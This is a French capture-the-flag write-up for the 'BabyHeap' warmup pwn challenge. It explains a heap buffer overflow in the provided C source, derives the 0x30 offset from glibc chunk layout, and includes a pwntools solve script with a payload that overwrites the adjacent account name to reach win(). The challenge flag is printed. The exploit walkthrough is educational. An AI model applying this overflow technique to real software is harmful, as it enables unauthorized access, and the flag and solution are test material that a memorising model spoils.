# BabyHeap — Warmup (pwn)

BabyHeap est un challenge de warmup pwn (id 79, dynamic) de l'auteur t4k1, exposé sur `nc warmup-baby-heap.challenges.bsides.shellmates.club 12003`. L'archive `dist.zip` fournit `main.c`, un `Dockerfile` et le binaire `chall`. L'énoncé tient en une phrase : « Write a short bio. Only admin gets the flag. » Le flag final est `shellmates{h34p_chunks_l1v3_n3xt_d00r_t00}`.

## Une bio qui déborde sur le compte voisin

Le programme alloue un tampon pour une biographie (`bio`), puis un compte (`acc`) initialisé à `"guest"`. Il lit notre bio, affiche le nom du compte et donne le flag si ce nom vaut `"admin"`. Le code source fourni est le suivant :

```c
struct account {
    char user[16];
};

static void win(void) {
    char buf[128];
    int fd = open("flag.txt", O_RDONLY);
    ssize_t n = read(fd, buf, sizeof(buf));
    if (n > 0) write(1, buf, n);
    _exit(0);
}

int main(void) {
    ...
    char *bio = malloc(0x20);
    struct account *acc = malloc(sizeof(struct account));
    strcpy(acc->user, "guest");

    printf("Bio: ");
    read(0, bio, 0x100);

    printf("Logged in as: %s\n", acc->user);
    if (strcmp(acc->user, "admin") == 0)
        win();
    puts("Admins only.");
    return 0;
}
```

Le bug est classique : `bio` fait 32 octets (`malloc(0x20)`) mais on lit `0x100` octets avec `read`. C'est un **heap buffer overflow**. Les deux allocations sont faites l'une après l'autre sans libération : sur le tas, les deux blocs sont contigus. En débordant `bio`, on atteint donc le contenu de `acc->user`.

![Ghidra — décompilation de main() pour BabyHeap](img/bsides/ghidra-babyheap.png)

*Capture Ghidra : `main()` lit une bio puis vérifie `acc->user` pour appeler `win()`.*

## Pourquoi l'offset est 0x30 et pas 0x20

Il ne faut pas raisonner uniquement avec la taille demandée à `malloc`. Sur glibc x86-64 (ici Ubuntu 24.04, glibc 2.39) :

- `malloc(0x20)` réserve un chunk de taille `0x30`, en-tête de `0x10` octets compris, avec alignement sur 16 octets ;
- `malloc(sizeof(struct account))` = `malloc(0x10)` réserve un chunk de taille `0x20`.

L'espace utilisateur de `bio` commence à `chunk_bio + 0x10`. Le chunk suivant (`acc`) commence à `chunk_bio + 0x30`, et son espace utilisateur à `chunk_bio + 0x40`. Il y a donc **0x30 octets entre `bio` et `acc->user`**. On peut le vérifier empiriquement en local avec un faux `flag.txt`, en testant plusieurs offsets :

| Offset avant `"admin"` | Résultat affiché | Interprétation |
|---|---|---|
| `0x20` | `guest` | n'atteint pas `acc` |
| `0x28` | `guest` | n'atteint pas `acc->user` |
| `0x30` | `admin` puis flag | offset correct |
| `0x38` | `AAAAAAAAadmin` | on a écrit au milieu de `acc->user` |

À l'offset `0x30`, on écrase aussi l'en-tête du chunk `acc` (entre `bio` et `acc->user`) avec des `A`. Ce n'est pas grave ici : après le débordement, le programme n'appelle plus `malloc`/`free` ; il se contente de lire `acc->user` avec `strcmp` et `printf`.

## Écrire "admin" dans le chunk voisin

Le payload est donc `b"A" * 0x30 + b"admin\x00"`. Le `\x00` final est important : `strcmp` compare des chaînes terminées par un octet nul. Si l'on envoie un saut de ligne ou des octets supplémentaires après `"admin"`, la chaîne ne vaut plus exactement `"admin"`. Avec ce payload, le programme affiche `Logged in as: admin`, la comparaison réussit et `win()` vide `flag.txt` sur la sortie :

```text
Logged in as: admin
shellmates{h34p_chunks_l1v3_n3xt_d00r_t00}
```

## Le script complet

Le script de résolution, `challenges/warmup/babyheap/solve.py`, gère un mode local avec l'argument `local` et se connecte sinon au service distant. Il attend le prompt `Bio: `, envoie le payload et récupère toute la sortie avant d'extraire le flag au format `shellmates{...}` :

```python
#!/usr/bin/env python3
from pwn import *
import sys, os, re
os.chdir(os.path.dirname(os.path.abspath(__file__)))

context.log_level = 'info'

HOST = "warmup-baby-heap.challenges.bsides.shellmates.club"
PORT = 12003

def main():
    if len(sys.argv) > 1 and sys.argv[1] == "local":
        p = process("./chall")
    else:
        p = remote(HOST, PORT)
    # bio = malloc(0x20) puis acc = malloc(0x10), adjacents.
    # read(0, bio, 0x100) déborde sur acc : offset 0x30 jusqu'à acc->user.
    p.recvuntil(b"Bio: ")
    p.send(b"A" * 0x30 + b"admin\x00")
    out = p.recvall(timeout=5)
    print(out.decode(errors="replace"))
    m = re.search(rb"shellmates\{[^}]+\}", out)
    if m:
        print("FLAG:", m.group().decode())

if __name__ == "__main__":
    main()
```

## Le flag

```text
shellmates{h34p_chunks_l1v3_n3xt_d00r_t00}
```
